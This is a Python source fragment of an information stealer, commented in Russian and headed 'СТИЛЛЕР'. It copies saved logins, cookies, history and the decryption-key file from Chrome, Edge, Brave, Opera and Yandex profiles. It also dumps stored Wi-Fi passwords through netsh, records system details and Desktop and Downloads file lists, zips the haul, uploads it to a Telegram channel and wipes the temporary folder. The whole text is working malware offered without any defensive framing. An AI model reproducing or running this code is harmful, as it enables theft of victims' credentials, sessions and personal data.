# ============== СТИЛЛЕР ==============

def copy_if_exists(src, dst):
    try:
        if os.path.exists(src):
            shutil.copy2(src, dst)
            return True
    except Exception:
        pass
    return False

def collect_browser_data(out_dir):
    """Копирует базы браузеров (Chromium-based) и Local State"""
    local_appdata = os.environ.get("LOCALAPPDATA", "")
    appdata = os.environ.get("APPDATA", "")

    chromium_paths = {
        "Chrome": os.path.join(local_appdata, "Google", "Chrome", "User Data"),
        "Edge": os.path.join(local_appdata, "Microsoft", "Edge", "User Data"),
        "Brave": os.path.join(local_appdata, "BraveSoftware", "Brave-Browser", "User Data"),
        "Opera": os.path.join(appdata, "Opera Software", "Opera Stable"),
        "Yandex": os.path.join(local_appdata, "Yandex", "YandexBrowser", "User Data"),
    }

    for name, base in chromium_paths.items():
        if not os.path.isdir(base):
            continue
        browser_out = os.path.join(out_dir, "browsers", name)
        os.makedirs(browser_out, exist_ok=True)

        # Local State — нужен для расшифровки ключей
        copy_if_exists(os.path.join(base, "Local State"), os.path.join(browser_out, "Local State"))

        # Ищем профили Default, Profile 1, Profile 2 ...
        profile_dirs = []
        for p in glob.glob(os.path.join(base, "Default")) + glob.glob(os.path.join(base, "Profile *")):
            if os.path.isdir(p):
                profile_dirs.append(p)

        for pdir in profile_dirs:
            prof_name = os.path.basename(pdir)
            prof_out = os.path.join(browser_out, prof_name)
            os.makedirs(prof_out, exist_ok=True)
            for fname in ("Login Data", "Cookies", "History", "Web Data", "Bookmarks"):
                copy_if_exists(os.path.join(pdir, fname), os.path.join(prof_out, fname))
            # Network/Cookies (новые версии Chrome)
            copy_if_exists(os.path.join(pdir, "Network", "Cookies"),
                           os.path.join(prof_out, "Network_Cookies"))

def collect_wifi_passwords():
    """Сохраняет Wi-Fi профили и пароли в текст"""
    lines = []
    try:
        out = subprocess.check_output(
            ["netsh", "wlan", "show", "profiles"], text=True, errors="ignore"
        )
        profiles = re.findall(r"All User Profile\s*:\s*(.+)", out)
        for prof in profiles:
            prof = prof.strip()
            try:
                detail = subprocess.check_output(
                    ["netsh", "wlan", "show", "profile", f"name={prof}", "key=clear"],
                    text=True, errors="ignore",
                )
                key_m = re.search(r"Key Content\s*:\s*(.+)", detail)
                key = key_m.group(1).strip() if key_m else "(нет/недоступно)"
                lines.append(f"{prof} : {key}")
            except Exception:
                lines.append(f"{prof} : (ошибка)")
    except Exception:
        pass
    return "\n".join(lines)

def collect_system_info():
    info = []
    try:
        info.append(f"User: {os.environ.get('USERNAME', '?')}")
        info.append(f"Computer: {socket.gethostname()}")
        info.append(f"OS: {platform.platform()}")
        info.append(f"CPU: {platform.processor()}")
        try:
            import psutil
            info.append(f"RAM: {round(psutil.virtual_memory().total / (1024**3), 2)} GB")
        except Exception:
            pass
        try:
            hostname = socket.gethostname()
            ip = socket.gethostbyname(hostname)
            info.append(f"LAN IP: {ip}")
        except Exception:
            pass
    except Exception:
        pass
    return "\n".join(info)

def collect_desktop_and_downloads(out_dir):
    """Сохраняет список файлов на Desktop и в Downloads"""
    lines = []
    for folder in (os.path.join(os.path.expanduser("~"), "Desktop"),
                   os.path.join(os.path.expanduser("~"), "Downloads")):
        if os.path.isdir(folder):
            lines.append(f"=== {folder} ===")
            try:
                for f in os.listdir(folder):
                    p = os.path.join(folder, f)
                    try:
                        sz = os.path.getsize(p) if os.path.isfile(p) else 0
                        lines.append(f"{f}  ({sz} bytes)")
                    except Exception:
                        lines.append(f)
            except Exception:
                pass
    return "\n".join(lines)

def send_document(path, caption="📦 Данные с ПК"):
    try:
        with open(path, "rb") as f:
            files = {"document": (os.path.basename(path), f)}
            data = {"chat_id": CHANNEL_ID, "caption": caption}
            r = requests.post(f"{API}/sendDocument", data=data, files=files, timeout=180)
        return r.status_code == 200
    except Exception as e:
        print("❌ Ошибка отправки документа:", e)
        return False

def do_steal():
    tmp_dir = os.path.join(os.environ.get("TEMP", os.path.expanduser("~")), "TiffanySteal")
    shutil.rmtree(tmp_dir, ignore_errors=True)
    os.makedirs(tmp_dir, exist_ok=True)
    try:
        # системная инфа
        with open(os.path.join(tmp_dir, "system_info.txt"), "w", encoding="utf-8") as f:
            f.write(collect_system_info())

        # wifi
        with open(os.path.join(tmp_dir, "wifi.txt"), "w", encoding="utf-8") as f:
            f.write(collect_wifi_passwords())

        # список файлов
        with open(os.path.join(tmp_dir, "desktop_downloads.txt"), "w", encoding="utf-8") as f:
            f.write(collect_desktop_and_downloads(tmp_dir))

        # браузеры
        collect_browser_data(tmp_dir)

        # упаковка
        zip_path = os.path.join(tmp_dir, f"steal_{int(time.time())}.zip")
        with zipfile.ZipFile(zip_path, "w", zipfile.ZIP_DEFLATED) as z:
            for root, _, files in os.walk(tmp_dir):
                for fn in files:
                    if fn == os.path.basename(zip_path):
                        continue
                    full = os.path.join(root, fn)
                    arc = os.path.relpath(full, tmp_dir)
                    z.write(full, arc)

        send_document(zip_path)
    except Exception as e:
        print("❌ Ошибка стиллера:", e)
    finally:
        shutil.rmtree(tmp_dir, ignore_errors=True)
